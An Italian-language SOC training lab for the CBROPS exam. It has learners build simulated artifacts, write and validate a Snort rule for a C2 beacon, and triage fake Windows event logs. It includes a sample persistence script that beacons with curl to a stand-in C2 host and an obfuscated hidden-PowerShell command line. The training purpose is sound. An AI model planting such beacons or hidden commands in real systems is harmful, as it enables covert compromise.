# Lab 02 — Snort/Suricata Rules & Host Forensics Triage

## Obiettivo
Svolgere un'indagine combinata di **Network Intrusion Analysis** e **Host-Based Forensics** in `/tmp/cbrops_lab02`: scrivere e validare la logica di una regola Snort/Suricata con `content` + `pcre`, analizzare artefatti host Windows (Event Log XML 4624/4688/7045) e Linux (cron/systemd/hash SHA-256), e mappare l'incidente al **Diamond Model** e a **VERIS**.

## Domini Coperti
- **200-201 CBROPS — Domain 3**: Host-Based Analysis (20%)
- **200-201 CBROPS — Domain 4**: Network Intrusion Analysis (25%)
- **200-201 CBROPS — Domain 5**: Security Policies & Procedures (10%)

## Prerequisiti
- Ambiente Linux con `python3`, `grep`, `sha256sum`, `strings`, `file`.

---

## Step 1 — Creare Artefatti Host & Payload di Test

```bash
mkdir -p /tmp/cbrops_lab02/host_artifacts
cd /tmp/cbrops_lab02

# 1. Simulazione file sospetto estratto dalla directory /tmp dell'host compromesso
cat << 'EOF' > host_artifacts/systemd_helper.sh
#!/bin/bash
# Fake persistence script
C2="http://203.0.113.88:8080/gate.php?id=srv01"
curl -s -A "Mozilla/4.0 (compatible; MSIE 6.0)" "$C2" > /dev/null
EOF
chmod +x host_artifacts/systemd_helper.sh

# 2. Simulazione Windows Security & System Event Log (formato testo/XML)
cat << 'EOF' > host_artifacts/win_events.log
EventID=4625 Time=2026-12-03T10:01:02Z User=Administrator LogonType=10 SrcIP=198.51.100.90 SubStatus=0xC000006A
EventID=4625 Time=2026-12-03T10:01:04Z User=Administrator LogonType=10 SrcIP=198.51.100.90 SubStatus=0xC000006A
EventID=4624 Time=2026-12-03T10:01:15Z User=svc_backup LogonType=10 SrcIP=198.51.100.90
EventID=4688 Time=2026-12-03T10:01:40Z Parent=winword.exe Process=powershell.exe CmdLine="powershell.exe -nop -w hidden -enc SQBFAFgA"
EventID=7045 Time=2026-12-03T10:02:05Z ServiceName=WinUpdateHelper ImagePath="C:\Users\Public\svchost.exe"
EventID=1102 Time=2026-12-03T10:03:00Z Message="The audit log was cleared" User=svc_backup
EOF
```

---

## Step 2 — Scrivere e Verificare una Regola Snort/Suricata con PCRE

```bash
cat << 'EOF' > local_soc.rules
alert tcp $HOME_NET any -> $EXTERNAL_NET $HTTP_PORTS (msg:"SOC-CUSTOM Suspicious Gate PHP C2 Beacon"; flow:to_server,established; content:"GET "; depth:4; content:"/gate.php"; nocase; pcre:"/\/gate\.php\?id=[a-z0-9]{3,12}/i"; classtype:trojan-activity; sid:1000101; rev:1;)
EOF

# Validazione logica PCRE della regola contro payload reale (simulazione motore regex)
python3 - << 'EOF'
import re

payload = "GET /gate.php?id=srv01 HTTP/1.1\r\nHost: 203.0.113.88:8080\r\nUser-Agent: Mozilla/4.0 (compatible; MSIE 6.0)\r\n\r\n"

# 1. Verifica content:"GET "; depth:4;
c1 = payload[:4] == "GET "
# 2. Verifica content:"/gate.php"; nocase;
c2 = "/gate.php" in payload.lower()
# 3. Verifica PCRE
c3 = bool(re.search(r"/gate\.php\?id=[a-z0-9]{3,12}", payload, re.IGNORECASE))

print(f"Check content1 (depth:4): {c1}")
print(f"Check content2 (nocase) : {c2}")
print(f"Check PCRE match        : {c3}")
assert c1 and c2 and c3, "La regola non ha fatto match!"
print("[OK] Regola Snort SID 1000101 VALIDATA (True Positive).")
EOF
```

---

## Step 3 — Host Forensics Triage & Estrazione IoC

```bash
# 1. Calcola SHA-256 dell'artefatto per ricerca su Cisco Secure Endpoint / VirusTotal
sha256sum host_artifacts/systemd_helper.sh

# 2. Estrai stringhe leggibili (URL, User-Agent) dal file sospetto
strings host_artifacts/systemd_helper.sh | grep -E "http|Mozilla"

# 3. Analizza la catena d'attacco nei log Windows
grep -E "EventID=(4624|4688|7045|1102)" host_artifacts/win_events.log
```

---

## Output Attesi & Verifica Finale

Completa la seguente matrice di verifica sulla base dell'output raccolto:
1. **Regola Snort (`sid:1000101`)**: tutti e 3 i check (`depth:4`, `nocase`, `PCRE`) restituiscono `True` -> **True Positive**.
2. **Timeline Windows**:
   - `4625` -> `4624` con `LogonType=10`: brute force **RDP** riuscito sull'account `svc_backup` da `198.51.100.90`.
   - `4688`: `winword.exe` lancia `powershell.exe -nop -w hidden -enc ...` (esecuzione payload offuscato).
   - `7045`: installazione servizio di persistenza `WinUpdateHelper` con binario mascherato `C:\Users\Public\svchost.exe` (fuori da `C:\Windows\System32\`).
   - `1102`: cancellazione del Security Audit Log (**Defense Evasion / Anti-forensics**).
3. **Mappatura VERIS**:
   - **Actor**: External (`198.51.100.90`)
   - **Action**: Hacking (RDP brute force) + Malware (PowerShell / Fake service)
   - **Asset**: Server / User Device
   - **Attribute**: Integrity & Confidentiality
4. **Pulizia opzionale**: `rm -rf /tmp/cbrops_lab02`.
